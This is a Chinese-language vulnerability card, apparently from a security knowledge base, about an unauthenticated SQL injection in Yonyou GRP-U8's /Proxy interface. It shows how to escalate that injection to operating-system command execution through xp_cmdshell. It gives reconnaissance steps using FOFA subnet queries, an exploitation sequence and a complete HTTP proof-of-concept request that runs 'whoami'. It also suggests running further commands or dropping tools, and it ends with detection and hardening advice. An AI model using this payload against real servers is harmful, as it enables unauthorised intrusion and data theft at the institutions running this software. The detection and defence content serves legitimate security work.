---
id: web-java-component-yonyou-grp-u8-proxy-as-datarequest-xp-cmdshell-rce
title: 用友 GRP-U8 /Proxy r9packet AS_DataRequest 未授权注入：DataSetProviderData 的 Data 直拼 MSSQL，select db_name() 回显并 xp_cmdshell 执行命令
type: scenario
domain: web
path: web/java/component
technique: yonyou-grp-u8-proxy-r9packet-dataprovider-sqli-rce
tags:
- java
- yonyou
- grp-u8
- sqli
- mssql
- xp-cmdshell
- rce
- unauth
- component
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V879
  verified_at: '2026-11-16T22:46:52+08:00'
  notes: 已对照原文与全部8张图核对：OneForAll/C段/FOFA 侦察（图01-04）、GRP-U8 登录页（图05）、公开漏洞搜索（图06）、POST /Proxy cVer=9.8.0&dp=R9PACKET AS_DataRequest select db_name() 回显（图07，请求无 Cookie 且响应新建 JSESSIONID，支持未授权判断）、exec xp_cmdshell 'whoami' 回显 nt service#092;mssqlserver（图08）均一致；UPPER CASE XML 与截图一致（原文文字片段为小写但有截断/笔误）。cVer=9.8.0 是请求参数而非受影响版本声明，未设 versions；未复现目标。注：文章未明确写'未授权'，卡内未授权结论由截图中无会话请求即返回数据推断。
url: /docs/web/java/component/web-java-component-yonyou-grp-u8-proxy-as-datarequest-xp-cmdshell-rce/
draft: false
kb_aliases:
- 用友 GRP-U8 SQL注入
- GRP-U8 /Proxy 注入
- AS_DataRequest 注入
- DataSetProviderData RCE
- 用友高校内控 RCE
- r9packet xp_cmdshell
---

## 一句话结论

用友 GRP-U8（高校内控管理软件）的 `/Proxy` 接口未校验会话即可接收 `cVer` 与 `dp`（R9PACKET XML）；`AS_DataRequest` 的 `DataSetProviderData` 提供器把 `Data` 节点内容当原始 SQL 交给 MSSQL 执行，`select db_name()` 直接在 DataSet 响应的 ROW 中回显库名，`exec xp_cmdshell 'whoami'` 回显 `nt service\mssqlserver`，一次 POST 即从未授权 SQL 注入升级为数据库服务账号命令执行。

## 原理

- **入口**：GRP-U8 前端是 Manager 登录页，但 `/Proxy` 后端接口不校验登录态；请求体为普通表单 `cVer=9.8.0&dp=<R9PACKET ...>`。
- **R9 协议分派**：XML 中 `R9FUNCTION/NAME` 指定功能名 `AS_DataRequest`，`PARAMS` 里 `ProviderName=DataSetProviderData`、`Data` 为数据文本；后端按功能名执行时将 `Data` 内容作为 MSSQL 语句/命令文本执行，未参数化。
- **回显通道**：响应为 DataSet XML（`<R9RESULT><DATAPACKET><METADATA><ROWDATA><ROW .../>`），查询结果写入 ROW 属性；原文 `select db_name()` 的库名出现在 `ROW COLUMN1` 中。
- **升级 RCE**：`Data` 接受堆叠/`exec` 语句，MSSQL 开启 xp_cmdshell 时 `exec xp_cmdshell 'whoami'` 返回 `nt service\mssqlserver`（原文响应 `<ROW output="nt service#092;mssqlserver"/>`，`#092;` 即反斜杠转义），证明以 SQL Server 服务账号执行系统命令。
- **未授权原因**：Proxy 接口与登录页分离，仅靠前端页面做权限控制，接口层没有鉴权/ACL，因此外网可直接利用。

## 触发条件

- 目标暴露用友 GRP-U8（高校内控管理软件），`/Proxy` 可从外网访问且无鉴权。
- 后端为 MSSQL，R9 的 `AS_DataRequest`/`DataSetProviderData` 功能可用（原文请求带 `cVer=9.8.0`）。
- SQL 注入只需接口可达；RCE 额外要求目标 SQL Server 已启用或允许 `xp_cmdshell`（服务账号具备权限）。
- 原文通过子域名收集与 FOFA `ip="<C段>/24" && status_code="200"` 定位校内脆弱资产。

## 利用步骤

1. 信息收集：子域名枚举拿到少量站点后，转向 C 段；FOFA `ip="x.x.x.0/24" && status_code="200"` 枚举存活站点，识别用友 GRP-U8 登录页。
2. 向 `/Proxy` 发送 `cVer=9.8.0&dp=<R9PACKET ... Data=select db_name()>`，从 DataSet 响应读取库名，确认 SQL 注入。
3. 将 `Data` 换成 `exec xp_cmdshell 'whoami'`，响应 `ROW output` 中出现 `nt service\mssqlserver`，确认命令执行。
4. 继续用 `exec xp_cmdshell '<cmd>'` 执行任意命令/落工具，或改用 SQL 注入继续取数据。

## PoC

```http
POST /Proxy HTTP/1.1
Host: target:8088
Content-Type: application/x-www-form-urlencoded
Content-Length: 354

cVer=9.8.0&dp=<?xml version="1.0" encoding="GB2312"?><R9PACKET version="1"><DATAFORMAT>XML</DATAFORMAT><R9FUNCTION><NAME>AS_DataRequest</NAME><PARAMS><PARAM><NAME>ProviderName</NAME><DATA format="text">DataSetProviderData</DATA></PARAM><PARAM><NAME>Data</NAME><DATA format="text">exec xp_cmdshell 'whoami'</DATA></PARAM></PARAMS></R9FUNCTION></R9PACKET>
```

把 `Data` 换成 `select db_name()` 即库名回显变体；响应形如：

```xml
<ROWDATA><ROW COLUMN1="<当前库名>"/></ROWDATA>
<ROWDATA><ROW output="nt service#092;mssqlserver"/></ROWDATA>
```

## 变体与关联

- 用友其他产品链：[[web-java-component-yonyou-u8-servicedispatcher-invocationinfo-readexternal-cc6]]、[[web-java-component-yonyou-u8cloud-multi-service-sqli]]（均非 GRP-U8 的 /Proxy 入口）。
- 公开资料中 GRP-U8 同类接口还有 XXE 等复现文章，原文仅验证了 SQL 注入与 xp_cmdshell RCE，未验证的变体不作展开。
- 通用 MSSQL 命令执行取证与检测见 [[defense-forensics-mssql-tds-xpcmdshell-traffic-replay]]。
- 边界：`/Proxy` 前置鉴权/网络隔离、后端非 MSSQL、`xp_cmdshell` 关闭或服务账号无权限时，RCE 不可用（SQL 注入仍可能成立）。

## 检测与防御

- 检测：POST `/Proxy` 且 body 含 `R9PACKET`、`AS_DataRequest`、`DataSetProviderData`、SQL 关键字或 `xp_cmdshell`；响应出现 `<ROWDATA><ROW ...>` 数据回显；同一来源对 C 段批量探测 GRP-U8 登录页。
- 防御：升级/打补丁；`/Proxy` 接口增加鉴权与访问控制，不要只靠前端登录页；WAF 对 dp XML 中的功能名与 SQL 关键字校验；数据库使用最小权限账号并禁用 `xp_cmdshell`；收敛错误回显；校内资产做资产清点与互联网暴露面治理。
